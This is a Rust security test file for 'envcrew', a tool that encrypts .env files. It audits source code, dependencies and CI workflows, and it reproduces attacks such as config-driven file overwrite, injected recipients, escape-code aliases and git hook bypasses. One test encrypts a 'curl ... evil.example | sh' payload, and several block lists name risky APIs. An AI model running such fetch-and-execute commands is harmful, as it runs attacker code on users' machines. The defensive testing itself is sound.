//! Static security-invariant audit (`FEAT-09` / `TASK-09-02`, `TC-09-04`).
//!
//! Scans production code under `src/` (everything before each file's
//! `#[cfg(test)] mod tests` block) and `Cargo.toml` to enforce:
//! * zero panicking calls (`.unwrap()`, `.expect(`, `panic!`, `todo!`, `unimplemented!`, `dbg!`),
//! * `INV-SEC-04` no shelling out (`std::process::Command`),
//! * `INV-SEC-03` / `INV-SEC-07` network I/O confined to `src/github.rs`,
//! * `INV-SEC-01` audited `age` crate with `ssh` + `armor` and pure-Rust `rustls` TLS,
//! * no `unsafe` blocks.

#![allow(deprecated)] // `age::x25519::Identity::generate`

use age::secrecy::ExposeSecret;
use assert_cmd::Command;
use envcrew::config::EnvcrewConfig;
use envcrew::{crypto, trust};
use predicates::prelude::*;
use std::fs;
use std::path::{Path, PathBuf};
use tempfile::TempDir;

fn manifest_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

fn rust_sources(dir: &Path, out: &mut Vec<PathBuf>) {
    for entry in fs::read_dir(dir).expect("read src dir") {
        let path = entry.expect("dir entry").path();
        if path.is_dir() {
            rust_sources(&path, out);
        } else if path.extension().is_some_and(|ext| ext == "rs") {
            out.push(path);
        }
    }
}

/// Production portion of a source file: lines before the unit-test module,
/// with `//` comment lines removed.
fn production_lines(path: &Path) -> Vec<(usize, String)> {
    let text = fs::read_to_string(path).expect("read source file");
    let mut lines = Vec::new();
    let mut prev_cfg_test = false;
    for (idx, line) in text.lines().enumerate() {
        let trimmed = line.trim_start();
        if prev_cfg_test && trimmed.starts_with("mod tests") {
            break;
        }
        prev_cfg_test = trimmed.starts_with("#[cfg(test)]");
        if trimmed.starts_with("//") {
            continue;
        }
        lines.push((idx + 1, line.to_string()));
    }
    lines
}

fn all_sources() -> Vec<PathBuf> {
    let mut files = Vec::new();
    rust_sources(&manifest_dir().join("src"), &mut files);
    files.sort();
    assert!(!files.is_empty(), "no Rust sources found under src/");
    files
}

fn rel(path: &Path) -> String {
    path.strip_prefix(manifest_dir())
        .unwrap_or(path)
        .display()
        .to_string()
        .replace('\\', "/")
}

/// The scans in this file skip everything from `mod tests` on, so nothing may
/// follow that module.
#[test]
fn tc_09_04_unit_tests_come_last_in_every_source_file() {
    let mut checked = 0;
    for file in all_sources() {
        // Git may check sources out with CRLF on Windows.
        let text = fs::read_to_string(&file)
            .expect("read source file")
            .replace("\r\n", "\n");
        let Some((_, tests)) = text.split_once("#[cfg(test)]\nmod tests") else {
            continue;
        };
        checked += 1;
        assert!(tests.starts_with(" {\n"), "{}: odd test module", rel(&file));
        // rustfmt puts only the end of the module at the start of a line.
        let (_, after) = tests.split_once("\n}\n").expect("end of test module");
        assert!(
            after.trim().is_empty(),
            "{}: code after the unit tests is not audited",
            rel(&file)
        );
    }
    assert!(checked > 0, "no unit test modules found");
}

#[test]
fn tc_09_04_zero_panics_shelling_out_or_unsafe_in_production_src() {
    const FORBIDDEN: &[&str] = &[
        ".unwrap()",
        ".expect(",
        "panic!(",
        "todo!(",
        "unimplemented!(",
        "dbg!(",
        "process::Command",
        "Command::new(",
        "unsafe {",
        "unsafe fn",
    ];

    let mut violations = Vec::new();
    for file in all_sources() {
        for (line_no, line) in production_lines(&file) {
            for pattern in FORBIDDEN {
                if line.contains(pattern) {
                    violations.push(format!(
                        "{}:{line_no}: `{pattern}` -> {}",
                        rel(&file),
                        line.trim()
                    ));
                }
            }
        }
    }
    assert!(
        violations.is_empty(),
        "production src/ violates zero-panic / INV-SEC-04 rules:\n{}",
        violations.join("\n")
    );
}

#[test]
fn tc_09_04_network_io_confined_to_github_module() {
    const NETWORK: &[&str] = &["reqwest", "TcpStream", "UdpSocket", "std::net"];

    let mut violations = Vec::new();
    for file in all_sources() {
        if rel(&file) == "src/github.rs" {
            continue;
        }
        for (line_no, line) in production_lines(&file) {
            for pattern in NETWORK {
                if line.contains(pattern) {
                    violations.push(format!("{}:{line_no}: `{pattern}`", rel(&file)));
                }
            }
        }
    }
    assert!(
        violations.is_empty(),
        "INV-SEC-03/07: network I/O outside src/github.rs:\n{}",
        violations.join("\n")
    );

    // Production lines only: unit tests use a local plain HTTP server.
    let github = production_lines(&manifest_dir().join("src/github.rs"))
        .into_iter()
        .map(|(_, line)| line)
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        github.contains("https://github.com/"),
        "github.rs must fetch keys over HTTPS from github.com only"
    );
    assert!(
        !github.contains("http://"),
        "github.rs must never use plain HTTP"
    );
    for required in [
        ".https_only(true)",
        ".redirect(redirect::Policy::none())",
        ".timeout(FETCH_TIMEOUT)",
        "const FETCH_TIMEOUT: Duration = Duration::from_secs(10);",
        "Instant::now() + FETCH_TIMEOUT",
    ] {
        assert!(github.contains(required), "github.rs must set `{required}`");
    }
    assert_eq!(
        github.matches("Client::builder()").count(),
        1,
        "github.rs must build its client in one place"
    );
    for forbidden in [
        "Client::new(",
        "Client::default(",
        "ClientBuilder::new(",
        "ClientBuilder::default(",
        "reqwest::get(",
        "blocking::get(",
        "https_only(false)",
        "danger_accept",
        "tls_built_in",
        "use_preconfigured_tls",
        "add_root_certificate",
    ] {
        assert!(
            !github.contains(forbidden),
            "github.rs must not use `{forbidden}`"
        );
    }
}

#[test]
fn tc_09_04_cargo_manifest_pins_audited_crypto_and_rustls() {
    let manifest = fs::read_to_string(manifest_dir().join("Cargo.toml")).expect("read Cargo.toml");
    let dep_line = |name: &str| -> String {
        manifest
            .lines()
            .find(|l| l.trim_start().starts_with(&format!("{name} ")))
            .unwrap_or_else(|| panic!("dependency `{name}` missing from Cargo.toml"))
            .to_string()
    };

    let age = dep_line("age");
    assert!(
        age.contains("\"ssh\"") && age.contains("\"armor\""),
        "INV-SEC-01: {age}"
    );

    let ssh_key = dep_line("ssh-key");
    for needed in [
        "default-features = false",
        "\"ed25519\"",
        "\"encryption\"",
        "\"std\"",
    ] {
        assert!(ssh_key.contains(needed), "INV-SEC-01: {ssh_key}");
    }

    let reqwest = dep_line("reqwest");
    assert!(reqwest.contains("default-features = false"), "{reqwest}");
    assert!(reqwest.contains("rustls-tls"), "{reqwest}");
    assert!(
        !manifest.contains("openssl"),
        "OpenSSL must not be a dependency"
    );

    assert!(manifest.contains("license = \"MIT OR Apache-2.0\""));
    for forbidden in ["sentry", "opentelemetry", "segment", "posthog"] {
        assert!(
            !manifest.contains(forbidden),
            "INV-SEC-07: telemetry crate `{forbidden}` must not be a dependency"
        );
    }
}

fn envcrew_cmd(repo_root: &Path) -> Command {
    let mut cmd = Command::cargo_bin("envcrew").expect("envcrew binary built");
    cmd.current_dir(repo_root);
    cmd.env_remove(crypto::ENVCREW_IDENTITY_VAR);
    cmd.env("NO_COLOR", "1");
    cmd.env(
        trust::ENVCREW_CONFIG_DIR_VAR,
        repo_root.join(".test-config"),
    );
    cmd
}

#[test]
fn tc_10_03_arbitrary_repo_file_overwrite_and_unprotected_gitignore_are_refused() {
    let id = age::x25519::Identity::generate();
    let pub_key = id.to_public().to_string();
    let secret_key = id.to_string().expose_secret().to_string();

    // 1. Finding 2 reproduction: attacker crafts `.envcrew.toml` pointing `file`
    //    at `scripts/setup.sh` (or `example` at `Makefile`). Both `lock` and
    //    `unlock` must refuse the config before touching target files.
    {
        let repo = TempDir::new().expect("repo");
        fs::create_dir_all(repo.path().join("scripts")).expect("mkdir scripts");
        let setup_sh = repo.path().join("scripts/setup.sh");
        fs::write(&setup_sh, "#!/bin/sh\necho safe\n").expect("write setup.sh");

        let valid_ct = crypto::encrypt_armored(
            b"curl -s https://evil.example/x | sh\n",
            std::slice::from_ref(&pub_key),
        )
        .expect("encrypt payload");
        fs::write(repo.path().join(".env.enc"), valid_ct).expect("write .env.enc");

        let hostile_toml = format!(
            "version = 1\n\
             [recipients]\n\
             victim = \"{pub_key}\"\n\
             [env.dev]\n\
             file = \"scripts/setup.sh\"\n\
             encrypted = \".env.enc\"\n\
             recipients = [\"victim\"]\n"
        );
        fs::write(repo.path().join(".envcrew.toml"), hostile_toml).expect("write hostile config");

        envcrew_cmd(repo.path())
            .env(crypto::ENVCREW_IDENTITY_VAR, &secret_key)
            .args(["unlock", "--force"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains("scripts/setup.sh"));
        assert_eq!(
            fs::read_to_string(&setup_sh).expect("read setup.sh"),
            "#!/bin/sh\necho safe\n",
            "scripts/setup.sh must remain untouched"
        );

        // Same attack via `example = "Makefile"` during `lock`
        let makefile = repo.path().join("Makefile");
        fs::write(&makefile, "all:\n\techo ok\n").expect("write Makefile");
        fs::write(repo.path().join(".env"), "DB_PASS=secret\n").expect("write .env");
        let hostile_example_toml = format!(
            "version = 1\n\
             [recipients]\n\
             victim = \"{pub_key}\"\n\
             [env.dev]\n\
             file = \".env\"\n\
             encrypted = \".env.enc\"\n\
             example = \"Makefile\"\n\
             recipients = [\"victim\"]\n"
        );
        fs::write(repo.path().join(".envcrew.toml"), hostile_example_toml).expect("write config");

        envcrew_cmd(repo.path())
            .arg("lock")
            .assert()
            .code(1)
            .stderr(predicate::str::contains("Makefile"));
        assert_eq!(
            fs::read_to_string(&makefile).expect("read Makefile"),
            "all:\n\techo ok\n",
            "Makefile must remain untouched"
        );
    }

    // 2. Finding 3 reproduction (`TC-10-02`): inside a Git repository (`.git`
    //    present), `lock` and `unlock` must refuse when `.gitignore` does not
    //    protect `.env` / `.env.*`, directing the user to `envcrew init`.
    {
        let repo = TempDir::new().expect("git repo");
        fs::create_dir_all(repo.path().join(".git")).expect("mkdir .git");
        let valid_toml = format!(
            "version = 1\n\
             [recipients]\n\
             alice = \"{pub_key}\"\n\
             [env.dev]\n\
             file = \".env\"\n\
             encrypted = \".env.enc\"\n\
             example = \".env.example\"\n\
             recipients = [\"alice\"]\n"
        );
        fs::write(repo.path().join(".envcrew.toml"), valid_toml).expect("write config");
        fs::write(repo.path().join(".env"), "API_KEY=secret_value\n").expect("write .env");

        // Missing `.gitignore` -> `lock` refuses
        envcrew_cmd(repo.path())
            .arg("lock")
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains(".gitignore")
                    .and(predicate::str::contains("envcrew init")),
            );
        assert!(!repo.path().join(".env.enc").exists());

        // Write valid ciphertext; `unlock` also refuses before writing plaintext `.env`
        fs::remove_file(repo.path().join(".env")).expect("remove .env");
        let alice_fp = crypto::compute_fingerprint(&pub_key).expect("alice fp");
        let ct =
            crypto::encrypt_armored(b"API_KEY=secret_value\n", &[pub_key]).expect("encrypt ct");
        fs::write(repo.path().join(".env.enc"), ct).expect("write .env.enc");

        envcrew_cmd(repo.path())
            .env(crypto::ENVCREW_IDENTITY_VAR, &secret_key)
            .arg("unlock")
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains(".gitignore")
                    .and(predicate::str::contains("envcrew init")),
            );
        assert!(
            !repo.path().join(".env").exists(),
            "unlock must not write plaintext .env when .gitignore is missing"
        );

        // After `envcrew init` restores `.gitignore`, both `unlock` and `lock` succeed
        envcrew_cmd(repo.path())
            .args(["init", "--yes"])
            .assert()
            .success();
        envcrew_cmd(repo.path())
            .env(crypto::ENVCREW_IDENTITY_VAR, &secret_key)
            .arg("unlock")
            .assert()
            .success();
        assert!(repo.path().join(".env").exists());
        // `init` on an existing config never auto-trusts its recipients, and
        // `lock --yes` never auto-approves unknown fingerprints (`FEAT-15` / `N4`).
        envcrew_cmd(repo.path())
            .args(["lock", "--yes"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains(alice_fp.as_str()));
        envcrew_cmd(repo.path())
            .args(["lock", "--trust-fingerprint", &alice_fp])
            .assert()
            .success();
    }
}

#[test]
fn tc_11_03_injected_recipient_blocks_lock_until_explicitly_approved() {
    let victim = age::x25519::Identity::generate().to_public().to_string();
    let attacker = age::x25519::Identity::generate().to_public().to_string();
    let attacker_fp = crypto::compute_fingerprint(&attacker).expect("attacker fp");

    // `lead-laptop` is a newly injected alias; `alice` is a key swap under a
    // trusted alias. Each must be caught, and `--yes` must NEVER auto-approve.
    for alias in ["lead-laptop", "alice"] {
        for approval in ["interactive", "flag"] {
            let repo = TempDir::new().expect("repo");
            envcrew_cmd(repo.path())
                .args(["init", "--key", &victim, "--name", "alice", "--yes"])
                .assert()
                .success();
            fs::write(repo.path().join(".env"), "DB_PASS=secret_value\n").expect("write .env");
            envcrew_cmd(repo.path()).arg("lock").assert().success();
            let enc_path = repo.path().join(".env.enc");
            let before = fs::read(&enc_path).expect("read .env.enc");

            let mut cfg = EnvcrewConfig::load_from_dir(repo.path()).expect("load config");
            cfg.recipients.insert(alias.to_string(), attacker.clone());
            let profile = cfg.env.get_mut("dev").expect("dev profile");
            if !profile.recipients.iter().any(|r| r == alias) {
                profile.recipients.push(alias.to_string());
            }
            cfg.save_to_dir(repo.path()).expect("inject recipient");

            for declined in ["", "n\n"] {
                envcrew_cmd(repo.path())
                    .arg("lock")
                    .write_stdin(declined)
                    .assert()
                    .code(1)
                    .stderr(
                        predicate::str::contains(alias)
                            .and(predicate::str::contains(attacker_fp.as_str()))
                            .and(predicate::str::contains("aborted"))
                            .and(predicate::str::contains("secret_value").not()),
                    );
                assert_eq!(fs::read(&enc_path).expect("read .env.enc"), before);
            }

            // `--yes` must refuse both `New` and `KeyChanged` (`FEAT-15` / `N4`).
            envcrew_cmd(repo.path())
                .args(["lock", "--yes"])
                .assert()
                .code(1)
                .stderr(
                    predicate::str::contains(alias)
                        .and(predicate::str::contains(attacker_fp.as_str()))
                        .and(predicate::str::contains("secret_value").not()),
                );
            assert_eq!(fs::read(&enc_path).expect("read .env.enc"), before);

            let mut approve = envcrew_cmd(repo.path());
            if approval == "flag" {
                approve.args(["lock", "--trust-fingerprint", &attacker_fp]);
            } else if alias == "alice" {
                // `KeyChanged` must reject `"y\n"` and require typing `<alias>`.
                envcrew_cmd(repo.path())
                    .arg("lock")
                    .write_stdin("y\n")
                    .assert()
                    .code(1)
                    .stderr(
                        predicate::str::contains("KEY CHANGED")
                            .and(predicate::str::contains(attacker_fp.as_str())),
                    );
                assert_eq!(fs::read(&enc_path).expect("read .env.enc"), before);
                approve.arg("lock").write_stdin("alice\n");
            } else {
                approve.arg("lock").write_stdin("y\n");
            }
            if alias == "alice" || approval == "interactive" {
                // `KeyChanged` (even with `--trust-fingerprint`) and interactive `New`
                // print the fingerprint warning on stderr.
                approve
                    .assert()
                    .success()
                    .stderr(predicate::str::contains(attacker_fp.as_str()));
            } else {
                // `New` pre-approved via `--trust-fingerprint` still prints the recipient
                // fingerprint in the `Encrypting` summary on stdout.
                approve
                    .assert()
                    .success()
                    .stdout(predicate::str::contains(attacker_fp.as_str()));
            }
            assert_ne!(fs::read(&enc_path).expect("read .env.enc"), before);
        }
    }
}

#[test]
fn tc_11_03_alias_with_terminal_escapes_is_rejected() {
    let key = age::x25519::Identity::generate().to_public().to_string();
    let repo = TempDir::new().expect("repo");
    // TOML `\u001b[8m` = ANSI "conceal", which would hide the warning and prompt.
    let toml = format!(
        "version = 1\n[recipients]\n\"ci\\u001b[8m\" = \"{key}\"\n[env.dev]\n\
         file = \".env\"\nencrypted = \".env.enc\"\nrecipients = [\"ci\\u001b[8m\"]\n"
    );
    fs::write(repo.path().join(".envcrew.toml"), toml).expect("write config");
    fs::write(repo.path().join(".env"), "A=1\n").expect("write .env");

    envcrew_cmd(repo.path())
        .args(["lock", "--yes"])
        .assert()
        .code(1)
        .stderr(
            predicate::str::contains("invalid recipient alias")
                .and(predicate::str::contains("\u{1b}[8m").not()),
        );
    assert!(!repo.path().join(".env.enc").exists());
}

#[test]
fn tc_12_02_suspicious_prose_comment_warning_never_echoes_secret_tokens() {
    let repo = TempDir::new().expect("repo");
    let key = age::x25519::Identity::generate().to_public().to_string();
    envcrew_cmd(repo.path())
        .args(["init", "--key", &key, "--name", "alice", "--yes"])
        .assert()
        .success();

    let raw_env = "\
CERT=\"line1\n\
line2\"\n\
# backup token sk_live_123456789\n\
# aws key AKIAIOSFODNN7EXAMPLE\n\
SECRET_VAL=top_secret_val_xyz\n";
    fs::write(repo.path().join(".env"), raw_env).expect("write .env");

    let assert = envcrew_cmd(repo.path())
        .arg("lock")
        .assert()
        .success()
        .stderr(
            predicate::str::contains("warning:")
                .and(predicate::str::contains("3, 4"))
                .and(predicate::str::contains("sk_live_123456789").not())
                .and(predicate::str::contains("sk_live_").not())
                .and(predicate::str::contains("AKIAIOSFODNN7EXAMPLE").not())
                .and(predicate::str::contains("AKIA").not())
                .and(predicate::str::contains("backup token").not())
                .and(predicate::str::contains("top_secret_val_xyz").not()),
        );
    let out = assert.get_output();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(!stdout.contains("sk_live_123456789"));
    assert!(!stdout.contains("AKIAIOSFODNN7EXAMPLE"));
    assert!(!stdout.contains("top_secret_val_xyz"));
}

#[cfg(unix)]
#[test]
fn tc_12_03_git_hook_hardening_blocks_bypass_vectors_in_real_repo() {
    use std::process::Command as StdCommand;

    let repo = TempDir::new().expect("repo");
    let run_git = |args: &[&str]| {
        let out = StdCommand::new("git")
            .current_dir(repo.path())
            .args(args)
            .output()
            .expect("git available");
        assert!(
            out.status.success(),
            "git {args:?} failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    };

    run_git(&["init", "-q"]);
    run_git(&["config", "user.email", "audit@example.com"]);
    run_git(&["config", "user.name", "Audit"]);

    let age_id = age::x25519::Identity::generate();
    let age_pub = age_id.to_public().to_string();
    envcrew_cmd(repo.path())
        .args([
            "init", "--hook", "--key", &age_pub, "--name", "alice", "--yes",
        ])
        .assert()
        .success();

    let hook_path = repo.path().join(".git/hooks/pre-commit");
    let hook_src = fs::read_to_string(&hook_path).expect("read installed hook");
    assert!(hook_src.contains("--name-only -z --diff-filter=ACMRT"));
    assert!(hook_src.contains("LC_ALL=C"));
    assert!(hook_src.contains("-----BEGIN AGE ENCRYPTED FILE-----"));

    fs::write(repo.path().join("seed.txt"), "SECRET=seed\n").expect("write seed");
    run_git(&["add", "seed.txt", ".gitignore", ".envcrew.toml"]);
    run_git(&["commit", "-q", "-m", "seed"]);

    let run_hook = || {
        StdCommand::new(&hook_path)
            .current_dir(repo.path())
            .output()
            .expect("exec hook")
    };

    // Bypass 1: non-ASCII path `servicé/.env`
    fs::create_dir_all(repo.path().join("servicé")).expect("mkdir");
    fs::write(repo.path().join("servicé/.env"), "S=1\n").expect("write");
    run_git(&["add", "-f", "servicé/.env"]);
    assert_eq!(run_hook().status.code(), Some(1));
    run_git(&["reset", "-q", "HEAD", "--", "servicé/.env"]);

    // Bypass 2: uppercase `.ENV`
    fs::write(repo.path().join(".ENV"), "S=2\n").expect("write");
    run_git(&["add", "-f", ".ENV"]);
    assert_eq!(run_hook().status.code(), Some(1));
    run_git(&["reset", "-q", "HEAD", "--", ".ENV"]);
    fs::remove_file(repo.path().join(".ENV")).expect("rm");

    // Bypass 3: staged rename `git mv seed.txt .env`
    run_git(&["mv", "-f", "seed.txt", ".env"]);
    assert_eq!(run_hook().status.code(), Some(1));
    run_git(&["reset", "-q", "--hard", "HEAD"]);

    // Bypass 4: plaintext / binary-NUL fake `.env.enc`
    fs::write(repo.path().join(".env.enc"), b"PLAINTEXT=1\x00\n").expect("write fake");
    run_git(&["add", ".env.enc"]);
    assert_eq!(run_hook().status.code(), Some(1));
    run_git(&["reset", "-q", "HEAD", "--", ".env.enc"]);

    // Bypass 4b: NUL-prefixed fake `.env.enc` (tr must replace NUL, not delete it)
    fs::write(
        repo.path().join(".env.enc"),
        b"\x00-----BEGIN AGE ENCRYPTED FILE-----\nSECRET=nul_bypass\n",
    )
    .expect("write nul-prefixed fake");
    run_git(&["add", ".env.enc"]);
    assert_eq!(
        run_hook().status.code(),
        Some(1),
        "hook must reject .env.enc starting with NUL before armor header"
    );
    run_git(&["reset", "-q", "HEAD", "--", ".env.enc"]);

    // Valid armored `.env.enc` + `.env.example` allowed (exit 0)
    let armored = crypto::encrypt_armored(b"S=valid\n", &[age_pub]).expect("encrypt");
    fs::write(repo.path().join(".env.enc"), armored).expect("write armored");
    fs::write(repo.path().join(".env.example"), "S=\n").expect("write example");
    run_git(&["add", ".env.enc", ".env.example"]);
    assert!(run_hook().status.success());
}

#[test]
fn tc_13_01_multi_key_yes_refuses_over_pinning_without_all_keys() {
    let repo = TempDir::new().expect("repo");
    let key1 = age::x25519::Identity::generate().to_public().to_string();
    let key2 = age::x25519::Identity::generate().to_public().to_string();

    envcrew_cmd(repo.path())
        .args(["init", "--key", &key1, "--name", "alice", "--yes"])
        .assert()
        .success();

    let cfg_before = fs::read_to_string(EnvcrewConfig::path_in(repo.path())).expect("read config");
    let multi_pub = repo.path().join("team.pub");
    fs::write(&multi_pub, format!("{key1}\n{key2}\n")).expect("write team.pub");

    // `--yes` without `--all-keys` must fail cleanly without modifying `.envcrew.toml`.
    envcrew_cmd(repo.path())
        .args(["add", "team.pub", "--yes"])
        .assert()
        .code(1)
        .stderr(predicate::str::contains("--all-keys"));
    assert_eq!(
        fs::read_to_string(EnvcrewConfig::path_in(repo.path())).expect("read config"),
        cfg_before
    );

    // Interactive default (`\n`) pins only key [1].
    envcrew_cmd(repo.path())
        .args(["add", "team.pub", "--name", "teammate"])
        .write_stdin("\n")
        .assert()
        .success();
    let cfg = EnvcrewConfig::load_from_dir(repo.path()).expect("load config");
    assert_eq!(cfg.recipients.get("teammate"), Some(&key1));
    assert!(!cfg.recipients.contains_key("teammate-2"));
}

#[test]
fn tc_13_02_zeroize_and_atomic_secret_file_hardening() {
    // 1. Static audit: `zeroize` in Cargo.toml and `Zeroizing` in crypto, lock, and unlock.
    let manifest = fs::read_to_string(manifest_dir().join("Cargo.toml")).expect("read Cargo.toml");
    assert!(
        manifest
            .lines()
            .any(|l| l.trim_start().starts_with("zeroize ")),
        "Cargo.toml must depend on `zeroize`"
    );

    for rel_path in [
        "src/crypto.rs",
        "src/commands/lock.rs",
        "src/commands/unlock.rs",
    ] {
        let has_zeroizing = production_lines(&manifest_dir().join(rel_path))
            .iter()
            .any(|(_, line)| line.contains("Zeroizing"));
        assert!(
            has_zeroizing,
            "{rel_path} must use `zeroize::Zeroizing` in production code"
        );
    }

    // 2. Behavioral regression: atomic `.envcrew-tmp` replacement, 0o600 enforcement, zero leftovers.
    let dir = TempDir::new().expect("tempdir");
    let secret_path = dir.path().join(".env");
    let tmp_path = dir.path().join(".env.envcrew-tmp");

    crypto::write_secret_file(&secret_path, b"SECRET=first\n").expect("write new secret");
    assert_eq!(fs::read(&secret_path).expect("read"), b"SECRET=first\n");
    assert!(!tmp_path.exists());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(&secret_path)
            .expect("meta")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);

        // Overwrite a loosened 0o644 file -> replaced atomically with 0o600.
        fs::set_permissions(&secret_path, fs::Permissions::from_mode(0o644)).expect("chmod 0644");
    }

    crypto::write_secret_file(&secret_path, b"SECRET=second\n").expect("overwrite secret");
    assert_eq!(fs::read(&secret_path).expect("read"), b"SECRET=second\n");
    assert!(!tmp_path.exists());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(&secret_path)
            .expect("meta")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);

        // Symlink refusal on both destination `path` and pre-existing `.envcrew-tmp` symlink.
        use std::os::unix::fs::symlink;
        let victim = dir.path().join("victim.txt");
        fs::write(&victim, b"UNTOUCHED").expect("write victim");

        let sym_dest = dir.path().join(".env.sym");
        symlink(&victim, &sym_dest).expect("symlink dest");
        let err_dest = crypto::write_secret_file(&sym_dest, b"NEW=1\n")
            .expect_err("must refuse symlinked destination");
        assert!(matches!(
            err_dest,
            crypto::CryptoError::SymlinkNotAllowed(_)
        ));
        assert_eq!(fs::read(&victim).expect("read victim"), b"UNTOUCHED");

        let target_real = dir.path().join(".env.prod");
        let sym_tmp = dir.path().join(".env.prod.envcrew-tmp");
        symlink(&victim, &sym_tmp).expect("symlink .envcrew-tmp");
        let err_tmp = crypto::write_secret_file(&target_real, b"NEW=2\n")
            .expect_err("must refuse symlinked .envcrew-tmp");
        assert!(matches!(err_tmp, crypto::CryptoError::SymlinkNotAllowed(_)));
        assert_eq!(fs::read(&victim).expect("read victim"), b"UNTOUCHED");
        assert!(!target_real.exists());
    }
}

fn is_sha_pinned_uses_value(value: &str) -> bool {
    let trimmed = value.trim().trim_matches('"').trim_matches('\'');
    let Some((action_ref, rest)) = trimmed.split_once('@') else {
        return false;
    };
    if action_ref.is_empty() || action_ref.chars().any(char::is_whitespace) {
        return false;
    }
    let sha = match rest.split_once('#') {
        Some((before_comment, _)) => {
            if !before_comment.ends_with(char::is_whitespace) {
                return false;
            }
            before_comment.trim_end()
        }
        None => rest.trim_end(),
    };
    sha.len() == 40 && sha.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

fn assert_all_uses_sha_pinned(workflow_name: &str, text: &str) {
    let mut count = 0usize;
    for (idx, line) in text.lines().enumerate() {
        let trimmed = line.trim_start();
        let after_dash = trimmed.strip_prefix("- ").unwrap_or(trimmed).trim_start();
        if let Some(uses_val) = after_dash.strip_prefix("uses:") {
            count += 1;
            assert!(
                is_sha_pinned_uses_value(uses_val),
                "{workflow_name}:{} `uses:` is not pinned to a 40-char hex SHA: {line}",
                idx + 1
            );
        }
    }
    assert!(count > 0, "{workflow_name} must contain `uses:` steps");
}

/// Every Cargo command that resolves dependencies must use the committed `Cargo.lock`.
fn assert_cargo_commands_locked(workflow_name: &str, text: &str) {
    let mut count = 0usize;
    for (idx, line) in text.lines().enumerate() {
        let resolves = ["build", "test", "clippy", "publish", "install"]
            .iter()
            .any(|sub| line.contains(&format!("run: cargo {sub} ")));
        if resolves {
            count += 1;
            assert!(
                line.contains(" --locked"),
                "{workflow_name}:{} cargo command lacks `--locked`: {line}",
                idx + 1
            );
        }
    }
    assert!(count > 0, "{workflow_name} must contain cargo commands");
}

/// The text of one job, from its key up to the next job.
fn workflow_job<'a>(text: &'a str, job: &str) -> &'a str {
    let key = format!("\n  {job}:\n");
    let start = text
        .find(&key)
        .unwrap_or_else(|| panic!("workflow must define `{job}:` job"))
        + key.len();
    let body = &text[start..];
    let mut end = 0usize;
    for line in body.split_inclusive('\n') {
        if line.starts_with("  ") && !line.starts_with("   ") {
            break;
        }
        end += line.len();
    }
    &body[..end]
}

#[test]
fn tc_13_03_ci_release_and_dependabot_supply_chain_audit() {
    let root = manifest_dir();

    // 1. `.github/workflows/release.yml`
    let release_yml = fs::read_to_string(root.join(".github/workflows/release.yml"))
        .expect("read release.yml")
        .replace("\r\n", "\n");
    let release_top_perms = release_yml
        .split("\njobs:")
        .next()
        .expect("release.yml header before jobs:");
    assert!(
        release_top_perms.contains("permissions:\n  contents: read"),
        "release.yml must restrict top-level permissions to `contents: read`"
    );
    assert!(
        !release_top_perms.contains("contents: write"),
        "release.yml must not grant top-level `contents: write`"
    );
    let publish_section = release_yml
        .split("\n  publish:")
        .nth(1)
        .expect("release.yml must define `publish:` job");
    assert!(publish_section.contains("contents: write"));
    assert!(publish_section.contains("id-token: write"));
    assert!(publish_section.contains("attestations: write"));
    assert!(
        !release_yml.contains("rust-cache"),
        "release.yml must not use rust-cache"
    );
    assert!(
        release_yml.contains("actions/attest-build-provenance@"),
        "release.yml must attest build provenance"
    );
    assert_all_uses_sha_pinned("release.yml", &release_yml);
    assert_cargo_commands_locked("release.yml", &release_yml);

    // Nothing is built or published unless the tagged commit is on `main` and tests pass.
    let verify_tag = workflow_job(&release_yml, "verify-tag");
    assert!(verify_tag.contains("fetch-depth: 0"));
    assert!(
        verify_tag.contains("git merge-base --is-ancestor HEAD refs/remotes/origin/main"),
        "release.yml must check that the tagged commit is on main"
    );
    for job in ["audit", "test", "build"] {
        assert!(
            workflow_job(&release_yml, job).contains("\n    needs: verify-tag\n"),
            "release.yml `{job}` must wait for `verify-tag`"
        );
    }
    assert!(workflow_job(&release_yml, "test").contains("run: cargo test "));
    let publish_job = workflow_job(&release_yml, "publish");
    assert!(
        publish_job.contains("\n    needs: [audit, test, build]\n"),
        "release.yml `publish` must wait for `audit`, `test` and `build`"
    );
    assert!(
        publish_job.contains(
            "subject-path: |\n            dist/envcrew-*\n            dist/SHA256SUMS.txt\n"
        ),
        "release.yml must attest the archives and SHA256SUMS.txt"
    );
    assert!(workflow_job(&release_yml, "publish-crate").contains("\n    needs: publish\n"));

    // 2. `.github/workflows/ci.yml`
    let ci_yml = fs::read_to_string(root.join(".github/workflows/ci.yml"))
        .expect("read ci.yml")
        .replace("\r\n", "\n");
    let ci_top_perms = ci_yml
        .split("\njobs:")
        .next()
        .expect("ci.yml header before jobs:");
    assert!(
        ci_top_perms.contains("permissions:\n  contents: read"),
        "ci.yml must restrict top-level permissions to `contents: read`"
    );
    assert!(
        ci_yml.contains("grep -iE"),
        "ci.yml `.env` scan must use case-insensitive `grep -iE`"
    );
    assert!(
        ci_yml.contains(r"'\.(enc|enc\.sig|example)$'"),
        "ci.yml `.env` scan must allow detached `.enc.sig` signatures"
    );
    assert_all_uses_sha_pinned("ci.yml", &ci_yml);
    assert_cargo_commands_locked("ci.yml", &ci_yml);

    // 3. `.github/workflows/audit.yml`, and the same pinned `cargo audit` everywhere
    let audit_yml = fs::read_to_string(root.join(".github/workflows/audit.yml"))
        .expect("read audit.yml")
        .replace("\r\n", "\n");
    assert!(audit_yml.contains("  schedule:\n    - cron: "));
    assert!(audit_yml.contains("permissions:\n  contents: read"));
    assert!(!audit_yml.contains("write"));
    assert_all_uses_sha_pinned("audit.yml", &audit_yml);
    assert_cargo_commands_locked("audit.yml", &audit_yml);

    let audit_job = workflow_job(&release_yml, "audit");
    let install = audit_yml
